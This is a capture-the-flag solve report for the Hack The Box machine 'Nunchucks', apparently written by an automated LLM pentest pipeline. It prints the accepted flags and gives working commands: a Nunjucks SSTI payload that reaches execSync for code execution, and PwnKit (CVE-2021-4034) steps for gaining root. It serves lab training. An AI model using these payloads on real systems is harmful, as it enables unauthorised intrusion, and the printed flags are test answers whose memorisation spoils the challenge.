# Nunchucks (HTB machine 414)

- **Difficulty** 37 (Easy), Linux
- **Started** 2026-11-26T20:27:33Z, IP `10.129.95.252`
- **ArTeX task** 69
- **User flag** `9587b0ed347a61e9edd0070967938500` — accepted
- **Root flag** `a0e8059ca1f1afe27ee3f8cc6ec586da` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 233 blobs referencing `10.129.95.252`.
- ArTeX task `69`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Server-Side Template Injection (Nunjucks) in /api/submit email -> RCE as david (finding #134, `ssti`)
  - **high** — CVE-2021-4034 (PwnKit) in SUID /usr/bin/pkexec 0.105 -> root, bypassing AppArmor on /usr/bin/perl (finding #135, `local-privilege-escalation`)
  - **critical** — PwnKit CVE-2021-4034 in pkexec 0.105 (Ubuntu 20.04.3) - local root via SUID pkexec (finding #136, `privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: store.nunchucks.htb → 10.129.95.252, TCP 443 (TLS, nginx front end; Node.js/Express backend — task fact 888 records nginx/1.18.0 Ubuntu and /var/www/store.nunchucks/server.js managed by PM2 as pm2-david.service). (finding #134)
- Interface: POST /api/submit, header Content-Type: application/json, body {"email":"<payload>"}. (finding #134)
- Parameter: email (the only user-controlled value in the request; front-end wiring in /assets/js/main.js). (finding #134)
- Static vhost nunchucks.htb (landing page) and the rest of the store application were not tested for the same defect. (finding #134)
- Asset: 10.129.95.252, host nunchucks.htb / store.nunchucks.htb (Ubuntu 20.04.3 LTS (Focal Fossa), glibc 2.31-0ubuntu9.2). (finding #135)
- Vulnerable component: /usr/bin/pkexec, policykit-1 version 0.105 — unpatched for CVE-2021-4034. (finding #135)
- Attack precondition: any local code execution as a non-root user. On this box the foothold is the store.nunchucks.htb POST /api/submit newsletter email field, which is rendered by Nunjucks and gives command execution as david. (finding #135)
- Privileges obtained: root. Other setuid binaries present (su, sudo, mount, passwd, etc.) were not required. (finding #135)
- Host 10.129.95.252 — Ubuntu 20.04.3 LTS (Focal Fossa), glibc 2.31, assets #807 / #821. (finding #136)
- Binary /usr/bin/pkexec from policykit-1 0.105, -rwsr-xr-x 1 root root 31032 May 26 2021 (SUID root). (finding #136)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #134 (high, `ssti`) — Server-Side Template Injection (Nunjucks) in /api/submit email -> RCE as david**
- **Attack path:** The newsletter form of the store.nunchucks.htb vhost (HTB host 10.129.95.252) posts the email value to POST /api/submit, where it is concatenated into a Nunjucks template and rendered server-side. Template syntax in the supplied value ({{7*7}} → 49) is evaluated, and a range.constructor(...) escape reaches global.process.mainModule.require('child_process').execSync, giving command execution as the nginx/PM2 application user david (uid 1000) with no authentication required.
- **Reproduction / commands:** (1) Map the vhost locally (no public DNS for HTB names) and hit the store page: curl -sk --noproxy '*' --resolve store.nunchucks.htb:443:10.129.95.252 https://store.nunchucks.htb/ -o store.html — the page contains <form id="form"> with an email input and <h5 id="output"> … (2) Differential template test (engine fingerprint): curl -sk --noproxy '*' --resolve store.nunchucks.htb:443:10.129.95.252 -X POST https://store.nunchucks.htb/api/submit -H 'Content-Type: application/json' --data-binary '{"email":"{{7*7}}"}' Response: {"response":"You … (3) Command execution as david: --data-binary '{"email":"{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('id').toString()\")()}}"' Response begins You will receive updates on the following email address: uid=1000(david) … (4) Flag read / arbitrary command: run cat /home/david/user.txt through the same payload (see exec.py below); response contains <hex omitted>.

**Finding #135 (high, `local-privilege-escalation`) — CVE-2021-4034 (PwnKit) in SUID /usr/bin/pkexec 0.105 -> root, bypassing AppArmor on /usr/bin/perl**
- **Attack path:** The Nunchucks host (Ubuntu 20.04.3 LTS, 10.129.95.252) ships a vulnerable, setuid-root /usr/bin/pkexec (policykit-1 0.105). Any local user — here david, reached through the store.nunchucks.htb Nunjucks SSTI RCE — can exploit CVE-2021-4034 (PwnKit) to execute code inside the privileged pkexec process, gain uid=0, and read /root/root.txt.
- **Reproduction / commands:** (1) From the david shell, confirm the target is vulnerable: /etc/os-release # Ubuntu 20.04.3 LTS pkexec --version # pkexec version 0.105 stat -c '%U %G %A %s %y %n' /usr/bin/pkexec # -rwsr-xr-x 1 root root 31032 May 26 2021 /usr/bin/pkexec ldd --version | head -1 # (Ubuntu … (2) Create a working directory and the three PoC files (pwnkit.c, cve-2021-4034.c, Makefile) — see ## PoC for exact contents. In this engagement they were base64-encoded locally and re-materialised in /home/david/pwn: mkdir -p /home/david/pwn && cd /home/david/pwn echo … (3) Compile the PoC: make # cc --shared -fPIC -o pwnkit.so pwnkit.c # cc cve-2021-4034.c -o cve-2021-4034 # writes gconv-modules and GCONV_PATH=./pwnkit.so:. echo MAKE=$? # MAKE=0 (4) Run the exploit: ./cve-2021-4034 ; echo RUN=$? # RUN=0

**Finding #136 (critical, `privilege-escalation`) — PwnKit CVE-2021-4034 in pkexec 0.105 (Ubuntu 20.04.3) - local root via SUID pkexec**
- **Attack path:** The SUID-root binary /usr/bin/pkexec on the Nunchucks host (Ubuntu 20.04.3 LTS, polkit/policykit-1 0.105) is vulnerable to CVE-2021-4034 ("PwnKit"): when executed with argc == 0, pkexec re-uses argv[1] as envp, allowing an unprivileged user to inject GCONV_PATH/CHARSET and have glibc load an attacker-supplied gconv module as root. On this host any local user — here the web application user david (uid 1000), reachable through the confirmed Nunjucks SSTI in store.nunchucks.htb — obtains a uid=0(root) shell context and can read /root/root.txt. Same-defect note: finding #135 (node 896, intent 885) already reported this same CVE against the same SUID binary. This report is the end-to-end repeat …
- **Reproduction / commands:** (1) Confirm the preconditions as david: id; cat /etc/os-release | head -2; pkexec --version; ls -l /usr/bin/pkexec; gcc --version | head -1; ls -d /usr/lib/x86_64-linux-gnu/gconv Expected: uid=1000(david), Ubuntu 20.04.3 LTS, pkexec version 0.105, -rwsr-xr-x 1 root root … (2) Stage the exploit in /tmp/pk5: write pwnkit2.c (full source in the PoC section), then gcc pwnkit2.c -o pwnkit2. (3) Run it and read the results: cd /tmp/pk5 && timeout 20 ./pwnkit2; echo pwnkit_rc=$?; cat /tmp/pk5/uid.txt; cat /tmp/pk5/root.txt; cat /home/david/root.txt (the injected gconv_init() calls setuid(0);setgid(0);seteuid(0);setegid(0) then system(...)). (4) Operational note: the Node app is single-threaded; an execSync command exiting non-zero crashes it (nginx 502 for a few seconds). Always terminate SSTI command strings with true. Command that was actually executed through the SSTI (helper exec.py, PoC section): cd …

### Privilege escalation

- **Finding #135 (high) — CVE-2021-4034 (PwnKit) in SUID /usr/bin/pkexec 0.105 -> root, bypassing AppArmor on /usr/bin/perl:** The Nunchucks host (Ubuntu 20.04.3 LTS, 10.129.95.252) ships a vulnerable, setuid-root /usr/bin/pkexec (policykit-1 0.105). Any local user — here david, reached through the store.nunchucks.htb Nunjucks SSTI RCE — can exploit CVE-2021-4034 (PwnKit) to execute code inside the privileged pkexec process, gain uid=0, and read /root/root.txt.
- **Finding #136 (critical) — PwnKit CVE-2021-4034 in pkexec 0.105 (Ubuntu 20.04.3) - local root via SUID pkexec:** The SUID-root binary /usr/bin/pkexec on the Nunchucks host (Ubuntu 20.04.3 LTS, polkit/policykit-1 0.105) is vulnerable to CVE-2021-4034 ("PwnKit"): when executed with argc == 0, pkexec re-uses argv[1] as envp, allowing an unprivileged user to inject GCONV_PATH/CHARSET and have glibc load an attacker-supplied gconv module as root. On this host any local user — here the web application user david (uid 1000), reachable through the confirmed Nunjucks SSTI in store.nunchucks.htb …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 414).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=69` has status `done`, completed `2026-11-26T20:46:05.018628+00:00`.
- Findings recorded for this task: 3 (finding IDs #134, #135, #136).
- Measured impact recorded in finding reports: #134: Executed live against 10.129.95.252:443. Of 3 template-syntax probes sent, 2 were evaluated and 1 (${7*7}, EL-style) was echoed verbatim — so the engine is Nunjucks specifically, and the evaluation path is repeatable. One execSync('id') proved execution as uid=1000(david) … | #135: Executed live against 10.129.95.252, on 2026-11-26: 1 SUID binary (/usr/bin/pkexec, -rwsr-xr-x root root, 31032 bytes, dated May 26 2021) exploited with 1 published PoC; make returned MAKE=0 and the run returned RUN=0. Resulting identity inside the exploited process: uid=0(root) …

### Source references

- Queue entry: `notes/queue.json` (id 414, slug `nunchucks-414`, state `solved`, retired `true`).
- Task record: `data/tasks/69/` (66 files; task name `HTB Nunchucks (10.129.95.252)`).
- Local ARTEX task DB findings: #134, #135, #136.
- Captured transcripts: `data/transcripts/conv-135.jsonl`, `data/transcripts/conv-136.jsonl`, `data/transcripts/conv-137.jsonl`, `data/transcripts/exp69-planner.jsonl`, `data/transcripts/exp69-worker-i885.jsonl`, `data/transcripts/exp69-worker-i891.jsonl`, `data/transcripts/exp69-worker-i892.jsonl`, `data/transcripts/exp69-worker-i893.jsonl`, `data/transcripts/exp69-worker-i901.jsonl`, `data/transcripts/exp69-worker-i904.jsonl`, `data/transcripts/exp69-worker-i907.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 233 blobs referencing `10.129.95.252`.
- Historical ARTEX run log: `.work/logs/box-414.log` (main checkout).
